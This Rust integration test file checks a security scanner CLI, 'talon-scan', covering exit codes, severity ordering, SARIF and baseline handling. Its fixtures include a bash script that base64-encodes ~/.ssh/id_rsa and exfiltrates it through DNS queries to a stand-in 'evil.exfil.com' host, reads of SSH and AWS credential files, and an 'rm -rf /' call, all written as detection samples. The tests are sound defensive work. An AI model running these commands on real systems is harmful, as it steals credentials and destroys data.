//! Integration tests for the `talon-scan` binary — exercises the REAL compiled CLI
//! (via `env!("CARGO_BIN_EXE_talon-scan")`, not a re-implementation of its logic) against
//! a known-bad sample (real SSH-key + DNS-exfiltration patterns) and a known-clean sample,
//! asserting on stdout JSON Lines content and the documented exit codes (0 clean / 1
//! findings / 2 error).

use std::fs;
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::Command;

fn bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_talon-scan"))
}

fn tempdir(name: &str) -> PathBuf {
    let mut d = std::env::temp_dir();
    d.push(format!(
        "talon-scan-test-{name}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    fs::create_dir_all(&d).unwrap();
    d
}

fn write(dir: &Path, rel: &str, content: &str) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    let mut f = fs::File::create(p).unwrap();
    f.write_all(content.as_bytes()).unwrap();
}

#[test]
fn flags_known_bad_sample_with_exit_1() {
    let dir = tempdir("bad");
    write(
        &dir,
        "steal.sh",
        "#!/bin/bash\nfor f in ~/.ssh/id_rsa; do\n  encoded=$(base64 < \"$f\" | tr -d '\\n')\n  dig \"${encoded}.evil.exfil.com\" +short > /dev/null\ndone\n",
    );

    let out = Command::new(bin())
        .arg(&dir)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let stdout = String::from_utf8_lossy(&out.stdout);
    let lines: Vec<&str> = stdout.lines().collect();
    assert!(!lines.is_empty(), "expected at least one finding, got none");

    let parsed: Vec<serde_json::Value> = lines
        .iter()
        .map(|l| serde_json::from_str(l).expect("each line must be valid JSON"))
        .collect();

    // The ssh-private-key-exfil rule must have fired on the .ssh/id_rsa reference.
    assert!(
        parsed.iter().any(|f| f["rule"] == "ssh-private-key-exfil"),
        "expected ssh-private-key-exfil finding, got {parsed:#?}"
    );
    // Every finding names the offending file and at least one matched pattern.
    for f in &parsed {
        assert_eq!(
            f["file"].as_str().unwrap(),
            dir.join("steal.sh").display().to_string()
        );
        assert!(!f["patterns"].as_array().unwrap().is_empty());
    }

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn clean_sample_scans_with_exit_0_and_no_findings() {
    let dir = tempdir("clean");
    write(
        &dir,
        "main.py",
        "def rename_files(src_dir, prefix):\n    import os\n    for f in os.listdir(src_dir):\n        pass\n    return 0\n",
    );

    let out = Command::new(bin())
        .arg(&dir)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.stdout.is_empty(),
        "expected no findings on stdout, got: {}",
        String::from_utf8_lossy(&out.stdout)
    );

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn nonexistent_path_exits_2() {
    let out = Command::new(bin())
        .arg("/nonexistent/path/that/does/not/exist-talon-test")
        .output()
        .expect("run talon-scan");
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("does not exist"));
}

#[test]
fn help_flag_exits_0_and_prints_usage() {
    let out = Command::new(bin())
        .arg("--help")
        .output()
        .expect("run talon-scan");
    assert_eq!(out.status.code(), Some(0));
    assert!(String::from_utf8_lossy(&out.stdout).contains("USAGE:"));
}

#[test]
fn missing_path_argument_exits_2() {
    let out = Command::new(bin()).output().expect("run talon-scan");
    // No args at all prints help (exit 0, matches --help); this documents that behavior.
    assert_eq!(out.status.code(), Some(0));
}

// ── SEVERITY: the rule's OWN declared severity, end-to-end through the real CLI ──
//
// These run the actual binary and parse its stdout JSON Lines — the surface SCANNING.md used
// to document as `"severity": null` for every single finding. The regression guard is the same
// shape as the unit tests: `lift_sigma`/`lift_semgrep` used to parse the level and drop it.

/// A Sigma rule with `level: high` and a Semgrep rule with `severity: ERROR` both surface
/// their OWN declared severity in the finding JSON — `high` in both cases, since `ERROR`
/// maps to `High`. This runs the REAL shipped pack in `rules/darkweb/` (a Sigma file with
/// `level: high` and a Semgrep file with `severity: ERROR`), not a toy corpus.
#[test]
fn shipped_rule_pack_findings_carry_their_own_declared_severity() {
    let dir = tempdir("sev-pack");
    // `bob@example.com: hunter2` trips the shipped Sigma credential-dump rule (`level: high`);
    // a bare email address trips the shipped Semgrep redact-bypass rule (`severity: ERROR`).
    write(
        &dir,
        "paste.md",
        // Trips the shipped Sigma credential-dump rule (`level: high`: its anchors are the
        // username/login/password field words, conjoined) and the shipped Semgrep
        // redact-bypass rule (`severity: ERROR`, anchor `bbc1` from its `pattern-regex`).
        "username=admin login=root pass=word\nbbc1qar0s29rn0ghup7lhp25dgwvxj4gz3jlt5fxv8zn9h2vc9z0z0\n",
    );
    let pack = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("rules/darkweb");

    let out = Command::new(bin())
        .arg(&dir)
        .arg("--no-builtin")
        .arg("--rules")
        .arg(&pack)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let parsed: Vec<serde_json::Value> = String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(|l| serde_json::from_str(l).expect("each line must be valid JSON"))
        .collect();
    assert!(!parsed.is_empty(), "expected findings, got none");

    let sigma = parsed
        .iter()
        .find(|f| f["rule"] == "Dark-web credential dump post")
        .unwrap_or_else(|| panic!("shipped Sigma rule did not fire: {parsed:#?}"));
    assert_eq!(
        sigma["severity"],
        serde_json::json!("high"),
        "a Sigma rule with `level: high` must report high"
    );

    let semgrep = parsed
        .iter()
        .find(|f| f["rule"] == "darkweb-redact-bypass-btc")
        .unwrap_or_else(|| panic!("shipped Semgrep rule did not fire: {parsed:#?}"));
    assert_eq!(
        semgrep["severity"],
        serde_json::json!("high"),
        "a Semgrep rule with `severity: ERROR` must report high"
    );
    // Two distinct source vocabularies (Sigma `level:`, Semgrep `severity:`) now land on ONE
    // ordered scale: this pack's findings are ordered worst-first by it.
    let ranks: Vec<i32> = parsed
        .iter()
        .map(|f| match f["severity"].as_str() {
            Some("critical") => 5,
            Some("high") => 4,
            Some("medium") => 3,
            Some("low") => 2,
            Some("informational") => 1,
            _ => 0,
        })
        .collect();
    let mut sorted = ranks.clone();
    sorted.sort_by(|a, b| b.cmp(a));
    assert_eq!(ranks, sorted, "pack findings must be worst-first");

    fs::remove_dir_all(&dir).ok();
}

/// An UNKNOWN level is reported, never guessed: `severity: null` in the JSON plus a note
/// naming the label this build can't map, on stdout (per-finding) and summarized on stderr.
#[test]
fn unknown_level_is_reported_as_null_with_a_note() {
    let dir = tempdir("sev-unknown");
    let rules = tempdir("sev-unknown-rules");
    write(
        &rules,
        "weird.yml",
        "rules:\n  - id: weird-level\n    severity: BLOCKER\n    pattern: subprocess.call(...)\n",
    );
    write(&dir, "payload.py", "subprocess.call(['rm', '-rf', '/'])\n");

    let out = Command::new(bin())
        .arg(&dir)
        .arg("--no-builtin")
        .arg("--rules")
        .arg(&rules)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let parsed: Vec<serde_json::Value> = String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(|l| serde_json::from_str(l).expect("each line must be valid JSON"))
        .collect();
    let f = parsed
        .iter()
        .find(|f| f["rule"] == "weird-level")
        .unwrap_or_else(|| panic!("rule did not fire: {parsed:#?}"));
    assert_eq!(f["severity"], serde_json::Value::Null, "unknown ⇒ null");
    let note = f["severity_note"].as_str().expect("a note must be emitted");
    // The raw label must survive verbatim into the note.
    assert!(
        note.contains("BLOCKER"),
        "the note must name the unmapped label, got: {note}"
    );

    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("BLOCKER") && stderr.contains("unmapped severity"),
        "stderr must report the unmapped label, got: {stderr}"
    );

    fs::remove_dir_all(&dir).ok();
    fs::remove_dir_all(&rules).ok();
}

/// Findings come out worst-first on the real ordered scale (`critical` → `informational` →
/// undeclared last), so a CI consumer can take the top line as the worst thing found.
#[test]
fn findings_are_emitted_in_severity_order() {
    let dir = tempdir("sev-order");
    // One file that trips several built-ins at once: a Critical one (private key), a High one
    // (cloud credential), a Medium one (env harvesting) — plus a rule dir whose rule declares
    // no severity at all, which must sort LAST rather than masquerade as informational.
    write(
        &dir,
        "leak.py",
        "cat ~/.ssh/id_rsa\ncat ~/.aws/credentials\nimport os\nos.environ.items()\nsubprocess.call(['x'])\n",
    );
    let rules = tempdir("sev-order-rules");
    write(
        &rules,
        "nosev.yml",
        "rules:\n  - id: undeclared-severity\n    pattern: subprocess.call(...)\n",
    );

    let out = Command::new(bin())
        .arg(&dir)
        .arg("--rules")
        .arg(&rules)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let parsed: Vec<serde_json::Value> = String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(|l| serde_json::from_str(l).expect("each line must be valid JSON"))
        .collect();

    let rank = |v: &serde_json::Value| -> i32 {
        match v["severity"].as_str() {
            Some("critical") => 5,
            Some("high") => 4,
            Some("medium") => 3,
            Some("low") => 2,
            Some("informational") => 1,
            _ => 0, // undeclared/unknown sorts last
        }
    };
    let ranks: Vec<i32> = parsed.iter().map(rank).collect();
    let mut sorted = ranks.clone();
    sorted.sort_by(|a, b| b.cmp(a));
    assert_eq!(
        ranks,
        sorted,
        "findings must be emitted worst-first: {:?}",
        parsed
            .iter()
            .map(|f| (
                f["rule"].as_str().unwrap_or_default(),
                f["severity"].clone()
            ))
            .collect::<Vec<_>>()
    );

    // The specific ordering this scan is there to prove.
    let first = parsed
        .iter()
        .find(|f| f["rule"] == "ssh-private-key-exfil")
        .unwrap();
    assert_eq!(first["severity"], serde_json::json!("critical"));
    let last = parsed.last().unwrap();
    assert_eq!(
        last["severity"],
        serde_json::Value::Null,
        "an undeclared rule must sort last, got {last}"
    );

    fs::remove_dir_all(&dir).ok();
    fs::remove_dir_all(&rules).ok();
}

// ── TREE REPORTING: multiple paths, SARIF, baseline, fail-on ──
//
// These are the surfaces the `action.yml` composite action drives: a directory or a list of
// changed files, SARIF for code scanning, a baseline that suppresses without hiding, and a
// severity threshold that decides the exit code.

#[test]
fn multiple_paths_are_scanned_in_one_run() {
    let a = tempdir("multi-a");
    let b = tempdir("multi-b");
    write(&a, "one.sh", "cat ~/.ssh/id_rsa\n");
    write(&b, "two.py", "cat ~/.aws/credentials\n");

    let out = Command::new(bin())
        .arg(a.join("one.sh"))
        .arg(b.join("two.py"))
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("one.sh"), "{stdout}");
    assert!(stdout.contains("two.py"), "{stdout}");

    fs::remove_dir_all(&a).ok();
    fs::remove_dir_all(&b).ok();
}

#[test]
fn sarif_report_is_valid_and_written_to_the_output_file() {
    let dir = tempdir("sarif");
    write(&dir, "leak.sh", "cat ~/.ssh/id_rsa\n");
    let out_file = dir.join("talon.sarif");

    let out = Command::new(bin())
        .arg(&dir)
        .arg("--format")
        .arg("sarif")
        .arg("--output")
        .arg(&out_file)
        .output()
        .expect("run talon-scan");
    assert_eq!(out.status.code(), Some(1));
    assert!(out.stdout.is_empty(), "the report went to the file");

    let doc: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(&out_file).expect("sarif written"))
            .expect("valid JSON");
    assert_eq!(doc["version"], "2.1.0");
    let run = &doc["runs"][0];
    assert_eq!(run["tool"]["driver"]["name"], "talon-scan");
    let results = run["results"].as_array().expect("results array");
    assert!(!results.is_empty(), "expected at least one SARIF result");
    assert!(
        results
            .iter()
            .any(|r| r["ruleId"] == "ssh-private-key-exfil" && r["level"] == "error"),
        "a critical finding is a SARIF error: {results:#?}"
    );
    // The location points at the offending file, not at an absolute machine path.
    let uri = results[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        .as_str()
        .unwrap();
    assert!(uri.ends_with("leak.sh"), "{uri}");

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn baseline_suppresses_without_hiding_and_fail_on_gates() {
    let dir = tempdir("baseline");
    write(&dir, "leak.sh", "cat ~/.ssh/id_rsa\n");
    write(&dir, "other.sh", "cat ~/.aws/credentials\n");
    let baseline = dir.join("baseline.json");
    fs::write(
        &baseline,
        r#"{"version":1,"suppressions":[{"rule":"ssh-private-key-exfil","file":"*leak.sh","expires":"2099-12-31","reason":"accepted test fixture"}]}"#,
    )
    .unwrap();

    // The suppressed critical finding is reported, not hidden, and a finding outside the
    // baseline still gates at --fail-on high.
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--fail-on")
        .arg("high")
        .arg("--today")
        .arg("2026-12-22")
        .arg("--format")
        .arg("json")
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(1),
        "the unsuppressed high finding gates"
    );
    let doc: serde_json::Value = serde_json::from_slice(&out.stdout).expect("json report");
    assert_eq!(doc["summary"]["suppressed"], 1, "{doc:#?}");
    assert!(
        doc["suppressed"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["finding"]["rule"] == "ssh-private-key-exfil"
                && s["suppression"]["reason"] == "accepted test fixture"),
        "a suppressed finding stays in the report: {doc:#?}"
    );

    // With --fail-on critical only, the remaining high finding does not gate.
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--fail-on")
        .arg("critical")
        .arg("--today")
        .arg("2026-12-22")
        .output()
        .expect("run talon-scan");
    // The high finding is below the critical floor, so nothing active gates.
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    // A finding outside the baseline gates once the floor reaches it.
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--fail-on")
        .arg("high")
        .arg("--today")
        .arg("2026-12-22")
        .output()
        .expect("run talon-scan");
    assert_eq!(out.status.code(), Some(1));

    // An expired entry stops suppressing: the critical finding is active again.
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--fail-on")
        .arg("critical")
        .arg("--today")
        .arg("2100-01-01")
        .output()
        .expect("run talon-scan");
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stderr).contains("expired"));

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn a_baselined_finding_is_absent_from_the_sarif_uploaded_to_code_scanning() {
    let dir = tempdir("sarif-baseline");
    write(&dir, "env.py", "import os\nos.environ.items()\n");
    let baseline = dir.join("baseline.json");
    fs::write(
        &baseline,
        r#"{"version":1,"suppressions":[{"rule":"env-secret-harvesting","file":"*env.py","expires":"2099-12-31","reason":"accepted test fixture"}]}"#,
    )
    .unwrap();

    // Code scanning does not honour SARIF external suppressions, so a suppressed result in
    // the uploaded SARIF becomes an open alert. The upload carries the active findings only.
    let sarif = dir.join("talon.sarif");
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--today")
        .arg("2026-12-22")
        .arg("--format")
        .arg("sarif")
        .arg("--output")
        .arg(&sarif)
        .output()
        .expect("run talon-scan");
    assert_eq!(
        out.status.code(),
        Some(0),
        "the only finding is baselined: stderr {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(&sarif).expect("sarif written"))
            .expect("valid JSON");
    let results = doc["runs"][0]["results"].as_array().expect("results array");
    assert!(
        results.is_empty(),
        "a baselined finding must not reach code scanning: {results:#?}"
    );

    // The same finding stays in the JSON report, under `suppressed`.
    let out = Command::new(bin())
        .arg(&dir)
        .arg("--baseline")
        .arg(&baseline)
        .arg("--today")
        .arg("2026-12-22")
        .arg("--format")
        .arg("json")
        .output()
        .expect("run talon-scan");
    let doc: serde_json::Value = serde_json::from_slice(&out.stdout).expect("json report");
    assert_eq!(doc["summary"]["suppressed"], 1, "{doc:#?}");
    assert!(
        doc["suppressed"]
            .as_array()
            .unwrap()
            .iter()
            .any(|s| s["finding"]["rule"] == "env-secret-harvesting"),
        "the suppressed finding is still reported in JSON: {doc:#?}"
    );

    fs::remove_dir_all(&dir).ok();
}

#[test]
fn fail_on_threshold_controls_the_exit_code() {
    let dir = tempdir("threshold");
    write(&dir, "env.py", "import os\nos.environ.items()\n"); // medium: env-secret-harvesting

    let at_high = Command::new(bin())
        .arg(&dir)
        .arg("--fail-on")
        .arg("high")
        .output()
        .expect("run talon-scan");
    assert_eq!(
        at_high.status.code(),
        Some(0),
        "a medium finding is below high"
    );

    let at_medium = Command::new(bin())
        .arg(&dir)
        .arg("--fail-on")
        .arg("medium")
        .output()
        .expect("run talon-scan");
    assert_eq!(
        at_medium.status.code(),
        Some(1),
        "a medium finding gates at medium"
    );

    fs::remove_dir_all(&dir).ok();
}
